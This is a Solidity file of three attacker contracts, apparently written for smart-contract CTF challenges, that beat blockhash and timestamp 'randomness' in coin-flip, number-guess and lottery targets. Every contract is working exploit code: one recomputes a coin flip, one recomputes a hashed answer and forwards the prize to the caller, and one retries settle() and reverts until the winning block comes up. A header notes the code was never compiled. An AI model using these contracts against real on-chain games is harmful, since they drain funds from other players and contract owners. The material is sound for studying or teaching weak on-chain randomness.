// SPDX-License-Identifier: MIT
// Beat on-chain 'randomness': compute the same value in the same transaction (Coinflip, Guess the new number, Predict the future).
// NOT compiled on the machine that wrote it (no solc there): run `forge build` once before a CTF.
pragma solidity ^0.8.20;

interface ICoinFlip {
    function flip(bool guess) external returns (bool);
}

// One call per block: cast send <addr> 'flip()' ... repeated ten times
contract PredictCoinFlip {
    ICoinFlip public immutable target;
    uint256 constant FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;

    constructor(address t) {
        target = ICoinFlip(t);
    }

    function flip() external {
        uint256 v = uint256(blockhash(block.number - 1));
        target.flip(v / FACTOR == 1);
    }
}

interface IGuess {
    function guess(uint8 n) external payable;
}

// Paste the target's exact expression. The prize comes back to this contract, then to you.
contract PredictGuess {
    function pwn(address t) external payable {
        uint8 answer = uint8(uint256(keccak256(abi.encodePacked(blockhash(block.number - 1), block.timestamp))));
        IGuess(t).guess{value: msg.value}(answer);
        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok, "payout failed");
    }

    receive() external payable {}
}

interface ILottery {
    function lockInGuess(uint8 n) external payable;
    function settle() external;
    function isComplete() external view returns (bool);
}

// "Commit first, answer later": lock any guess, then call settle() every block THROUGH this contract;
// it reverts (costing only gas) unless this block is the winning one.
contract SettleOnlyIfWin {
    ILottery public immutable target;

    constructor(address t) {
        target = ILottery(t);
    }

    function lock(uint8 n) external payable {
        target.lockInGuess{value: msg.value}(n);
    }

    function trySettle() external {
        target.settle();
        require(target.isComplete(), "not this block");
        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok, "payout failed");
    }

    receive() external payable {}
}
